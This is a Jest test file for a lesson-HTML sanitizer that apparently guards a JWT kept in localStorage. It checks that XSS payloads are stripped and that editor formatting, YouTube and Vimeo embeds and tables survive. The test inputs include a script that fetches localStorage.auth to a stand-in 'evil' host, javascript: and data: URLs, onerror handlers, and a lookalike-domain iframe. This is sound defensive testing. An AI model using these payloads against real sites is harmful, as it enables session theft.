import { looksLikePlainText, sanitizeLessonHtml } from './sanitize-lesson-html';

/**
 * The JWT lives in localStorage on the same origin that renders these bodies,
 * so a hole here is session theft. Each case below is a real payload shape.
 */
describe('sanitizeLessonHtml', () => {
  describe('strips script execution', () => {
    it('removes a script tag and its contents', () => {
      const out = sanitizeLessonHtml(
        '<p>Before</p><script>fetch("//evil/"+localStorage.auth)</script><p>After</p>',
      );

      expect(out).not.toContain('<script');
      // The script BODY must go too, not just its tags.
      expect(out).not.toContain('localStorage');
      expect(out).toContain('<p>Before</p>');
      expect(out).toContain('<p>After</p>');
    });

    it('drops inline event handlers', () => {
      const out = sanitizeLessonHtml('<p onclick="steal()">Click me</p>');

      expect(out).not.toContain('onclick');
      expect(out).toContain('Click me');
    });

    it('drops a javascript: href', () => {
      const out = sanitizeLessonHtml(
        '<a href="javascript:alert(document.cookie)">tap</a>',
      );

      expect(out).not.toContain('javascript:');
    });

    it('drops a data: href', () => {
      const out = sanitizeLessonHtml(
        '<a href="data:text/html;base64,PHNjcmlwdD4=">tap</a>',
      );

      expect(out).not.toContain('data:');
    });

    it('removes a frame pointing at a host outside the allowlist', () => {
      const out = sanitizeLessonHtml('<iframe src="//evil"></iframe>');

      expect(out).not.toContain('evil');
      // Nothing to display -> the element goes too, rather than leaving a box.
      expect(out).not.toContain('<iframe');
    });

    it('removes style blocks', () => {
      const out = sanitizeLessonHtml(
        '<style>body{display:none}</style><p>hi</p>',
      );

      expect(out).not.toContain('display:none');
      expect(out).toContain('<p>hi</p>');
    });

    it('strips an onerror handler from an image', () => {
      const out = sanitizeLessonHtml('<img src=x onerror="steal()">');

      expect(out).not.toContain('onerror');
      expect(out).not.toContain('steal');
    });
  });

  describe('keeps what the editor produces', () => {
    it('preserves formatting marks', () => {
      const html =
        '<p><strong>bold</strong> <em>italic</em> <s>struck</s> <code>code</code></p>';

      expect(sanitizeLessonHtml(html)).toBe(html);
    });

    it('preserves headings, lists, quotes and rules', () => {
      const html =
        '<h2>Title</h2><ul><li>one</li></ul><ol><li>two</li></ol><blockquote><p>q</p></blockquote><hr />';
      const out = sanitizeLessonHtml(html);

      expect(out).toContain('<h2>Title</h2>');
      expect(out).toContain('<li>one</li>');
      expect(out).toContain('<blockquote>');
      expect(out).toContain('<hr />');
    });

    it('preserves code blocks', () => {
      const out = sanitizeLessonHtml('<pre><code>const x = 1;</code></pre>');

      expect(out).toContain('<pre><code>const x = 1;</code></pre>');
    });

    it('keeps safe links and hardens them', () => {
      const out = sanitizeLessonHtml('<a href="https://example.com">docs</a>');

      expect(out).toContain('href="https://example.com"');
      // Reverse-tabnabbing protection is added, not merely allowed.
      expect(out).toContain('rel="noopener noreferrer nofollow"');
      expect(out).toContain('target="_blank"');
    });

    it('keeps text from unsupported tags rather than deleting it', () => {
      const out = sanitizeLessonHtml('<section><span>kept</span></section>');

      expect(out).toContain('kept');
      expect(out).not.toContain('<section>');
      expect(out).not.toContain('<span>');
    });
  });
});

describe('looksLikePlainText', () => {
  it('recognises lessons written before the editor existed', () => {
    expect(
      looksLikePlainText('HTML stands for HyperText Markup Language.'),
    ).toBe(true);
    expect(looksLikePlainText('Use a < b to compare numbers')).toBe(true);
  });

  it('recognises rich-text bodies', () => {
    expect(looksLikePlainText('<p>A paragraph</p>')).toBe(false);
  });
});

/**
 * The block editor widened the allowlist to media and tables. `iframe` is the
 * highest-risk entry in it, so the hostname gate gets the most attention.
 */
describe('sanitizeLessonHtml — rich blocks', () => {
  describe('iframes are restricted by hostname', () => {
    it('keeps a YouTube embed', () => {
      const out = sanitizeLessonHtml(
        '<div data-youtube-video><iframe src="https://www.youtube-nocookie.com/embed/abc123"></iframe></div>',
      );

      expect(out).toContain('youtube-nocookie.com/embed/abc123');
      expect(out).toContain('<iframe');
    });

    it('keeps a Vimeo embed', () => {
      const out = sanitizeLessonHtml(
        '<iframe src="https://player.vimeo.com/video/12345"></iframe>',
      );

      expect(out).toContain('player.vimeo.com');
    });

    it('drops a frame pointing anywhere else, element and all', () => {
      const out = sanitizeLessonHtml(
        '<iframe src="https://evil.example.com/phish"></iframe>',
      );

      expect(out).not.toContain('evil.example.com');
      expect(out).not.toContain('<iframe');
    });

    it('drops a frame whose host merely contains an allowed one', () => {
      const out = sanitizeLessonHtml(
        '<iframe src="https://www.youtube.com.evil.test/x"></iframe>',
      );

      expect(out).not.toContain('evil.test');
    });

    it('drops a javascript: frame', () => {
      const out = sanitizeLessonHtml(
        '<iframe src="javascript:alert(1)"></iframe>',
      );

      expect(out).not.toContain('javascript:');
    });

    it('hardens surviving frames', () => {
      const out = sanitizeLessonHtml(
        '<iframe src="https://www.youtube-nocookie.com/embed/x"></iframe>',
      );

      expect(out).toContain('loading="lazy"');
      expect(out).toContain('referrerpolicy="strict-origin-when-cross-origin"');
    });
  });

  describe('images', () => {
    it('keeps an https image with its alt text', () => {
      const out = sanitizeLessonHtml(
        '<img src="https://cdn.example.com/a.png" alt="A diagram">',
      );

      expect(out).toContain('src="https://cdn.example.com/a.png"');
      expect(out).toContain('alt="A diagram"');
      expect(out).toContain('loading="lazy"');
    });

    it('drops a javascript: image source', () => {
      const out = sanitizeLessonHtml('<img src="javascript:alert(1)">');

      expect(out).not.toContain('javascript:');
    });

    it('still drops an onerror handler', () => {
      const out = sanitizeLessonHtml(
        '<img src="https://cdn.example.com/a.png" onerror="steal()">',
      );

      expect(out).not.toContain('onerror');
    });
  });

  describe('tables and alignment', () => {
    it('keeps table structure', () => {
      const html =
        '<table><tbody><tr><th>Head</th></tr><tr><td>Cell</td></tr></tbody></table>';
      const out = sanitizeLessonHtml(html);

      expect(out).toContain('<table>');
      expect(out).toContain('<th>Head</th>');
      expect(out).toContain('<td>Cell</td>');
    });

    it('keeps text-align but nothing else from style', () => {
      const out = sanitizeLessonHtml(
        '<p style="text-align: center; position: fixed; top: 0">centred</p>',
      );

      expect(out).toContain('text-align:center');
      // A fixed-position overlay inside our own UI is a clickjacking surface.
      expect(out).not.toContain('position');
      expect(out).not.toContain('fixed');
    });

    it('rejects a text-align value outside the allowed set', () => {
      const out = sanitizeLessonHtml('<p style="text-align: url(evil)">x</p>');

      expect(out).not.toContain('url(');
    });
  });
});
